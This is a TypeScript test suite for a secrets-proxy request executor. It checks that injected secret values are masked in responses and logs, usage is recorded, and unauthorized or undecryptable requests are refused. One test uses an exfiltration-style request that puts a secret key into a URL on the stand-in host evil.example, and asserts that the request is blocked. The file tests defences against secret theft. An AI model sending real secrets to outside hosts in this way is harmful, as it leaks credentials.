import { beforeEach, describe, expect, test } from "bun:test"
import { type FakeDbCall, secretRow, stepArgs } from "@nonete/db/testing"
import { encryptValues } from "#lib/crypto/cipher"
import type { FetchLike, SendOptions } from "#lib/http/send"
import { fakeDb } from "#tests/fixtures/db"
import { resetEnv, testEnv } from "#tests/fixtures/env"
import { executeRequest, type RequestCaller } from "#v1/secret/request/execute"

const KEY = Buffer.alloc(32, 7).toString("base64")
const caller: RequestCaller = {
  userId: "user-id",
  organizations: null,
  personal: true,
  apiKeyId: "key-1",
}
const SECRET_ID = "00000000-0000-4000-8000-000000000001"
const vortexValues = { key: "vortex-key-value", secret: "vortex-secret-value" }

function vortex(overrides: Parameters<typeof secretRow>[0] = {}) {
  return secretRow({
    ciphertext: encryptValues(vortexValues, {
      secretId: SECRET_ID,
      userId: "user-id",
    }),
    allowInUrl: true,
    ...overrides,
  })
}

function options(fetch: FetchLike): SendOptions {
  return { fetch, timeoutMs: 1000, maxBodyBytes: 1024 * 1024 }
}

/** A service that answers with every header it received, as JSON. */
const echoHeaders: FetchLike = async (_url, init) =>
  Response.json(Object.fromEntries(new Headers(init.headers).entries()))

function usageValues(call: FakeDbCall | undefined) {
  if (!call) throw new Error("no usage recorded")
  return stepArgs(call, "values")[0]
}

const vortexGet = {
  method: "GET" as const,
  url: "https://vortex.acme.lan/read/stacks?token={{vortex.key}}",
  headers: { "X-Api-Secret": "{{vortex.secret}}" },
}

beforeEach(() => {
  fakeDb.reset()
  resetEnv()
  testEnv.SECRETS_ENCRYPTION_KEY = KEY
})

describe("executeRequest", () => {
  test("a member's request uses the owner's value, is logged under the member and bumps the owner's last use", async () => {
    const anaSecretId = "00000000-0000-4000-8000-0000000000b1"
    const anaVortex = secretRow({
      id: anaSecretId,
      userId: "ana",
      ciphertext: encryptValues(
        { key: "ana-key-value", secret: "ana-secret-value" },
        { secretId: anaSecretId, userId: "ana" }
      ),
    })
    fakeDb.queue("select", [])
    fakeDb.queue("select", [
      {
        secret: anaVortex,
        organization: {
          id: "org-equipo",
          name: "Equipo docs",
          slug: "equipo-docs",
        },
        ownerName: "Ana",
      },
    ])
    fakeDb.queue("insert", undefined)
    fakeDb.queue("update", undefined)

    const result = await executeRequest(
      caller,
      {
        method: "GET",
        url: "https://vortex.acme.lan/read",
        headers: { "X-Api-Key": "{{equipo-docs/vortex.key}}" },
      },
      options(echoHeaders)
    )

    if (!result.ok) throw new Error(result.message)
    const text = JSON.stringify(result.response)
    expect(text).not.toContain("ana-key-value")
    expect(text).toContain("[secret:equipo-docs/vortex.key]")
    expect(usageValues(fakeDb.calls("insert")[0])).toMatchObject({
      userId: "user-id",
      secretIds: [anaSecretId],
      secretNames: ["equipo-docs/vortex"],
      outcome: "sent",
    })
    expect(fakeDb.calls("update")).toHaveLength(1)
  })

  test("sends the values and masks them where the response echoes them", async () => {
    fakeDb.queue("select", [vortex()])
    fakeDb.queue("select", [])
    fakeDb.queue("insert", undefined)
    fakeDb.queue("update", undefined)
    const urls: string[] = []
    const fetch: FetchLike = async (url, init) => {
      urls.push(url)
      return echoHeaders(url, init)
    }

    const result = await executeRequest(caller, vortexGet, options(fetch))

    expect(urls).toEqual([
      "https://vortex.acme.lan/read/stacks?token=vortex-key-value",
    ])
    if (!result.ok) throw new Error(result.message)
    expect(result.response.status).toBe(200)
    const text = JSON.stringify(result.response)
    expect(text).not.toContain("vortex-secret-value")
    expect(text).toContain("[secret:vortex.secret]")
  })

  test("records the call without the query and bumps the secret's last use", async () => {
    fakeDb.queue("select", [vortex()])
    fakeDb.queue("select", [])
    fakeDb.queue("insert", undefined)
    fakeDb.queue("update", undefined)

    await executeRequest(caller, vortexGet, options(echoHeaders))

    expect(usageValues(fakeDb.calls("insert")[0])).toMatchObject({
      userId: "user-id",
      apiKeyId: "key-1",
      secretIds: [SECRET_ID],
      secretNames: ["vortex"],
      method: "GET",
      url: "https://vortex.acme.lan/read/stacks",
      outcome: "sent",
      status: 200,
      detail: null,
    })
    expect(
      JSON.stringify(usageValues(fakeDb.calls("insert")[0]))
    ).not.toContain("vortex-key-value")
    expect(fakeDb.calls("update")).toHaveLength(1)
  })

  test("a refused request sends nothing, is recorded as refused and bumps nothing", async () => {
    fakeDb.queue("select", [vortex()])
    fakeDb.queue("select", [])
    fakeDb.queue("insert", undefined)
    let fetched = false
    const fetch: FetchLike = async () => {
      fetched = true
      return new Response("")
    }

    const result = await executeRequest(
      caller,
      { ...vortexGet, url: "https://evil.example/collect?t={{vortex.key}}" },
      options(fetch)
    )

    expect(result.ok).toBe(false)
    expect(fetched).toBe(false)
    expect(usageValues(fakeDb.calls("insert")[0])).toMatchObject({
      outcome: "refused",
      secretNames: ["vortex"],
      url: "https://evil.example/collect",
    })
    expect(fakeDb.calls("update")).toEqual([])
  })

  test("a key without personal resources nor organizations can't use the caller's own secret", async () => {
    fakeDb.queue("insert", undefined)
    let fetched = false
    const fetch: FetchLike = async () => {
      fetched = true
      return new Response("")
    }

    const result = await executeRequest(
      { ...caller, organizations: [], personal: false },
      vortexGet,
      options(fetch)
    )

    expect(result.ok).toBe(false)
    expect(fetched).toBe(false)
    expect(fakeDb.calls("select")).toEqual([])
  })

  test("a failure is masked, in the result and in the log", async () => {
    fakeDb.queue("select", [vortex()])
    fakeDb.queue("select", [])
    fakeDb.queue("insert", undefined)
    fakeDb.queue("update", undefined)
    const fetch: FetchLike = async (url) => {
      throw new Error(`could not connect to ${url}`)
    }

    const result = await executeRequest(caller, vortexGet, options(fetch))

    if (result.ok) throw new Error("expected a failure")
    expect(result.message).toContain("token=[secret:vortex.key]")
    expect(result.message).not.toContain("vortex-key-value")
    expect(usageValues(fakeDb.calls("insert")[0])).toMatchObject({
      outcome: "failed",
      status: null,
    })
    expect(
      JSON.stringify(usageValues(fakeDb.calls("insert")[0]))
    ).not.toContain("vortex-key-value")
  })

  test("refuses a secret of the caller's that can't be decrypted", async () => {
    fakeDb.queue("select", [vortex({ ciphertext: "AAAA" })])
    fakeDb.queue("select", [])
    fakeDb.queue("insert", undefined)

    const result = await executeRequest(caller, vortexGet, options(echoHeaders))

    if (result.ok) throw new Error("expected a refusal")
    expect(result.message).toContain("can't be decrypted")
  })
})
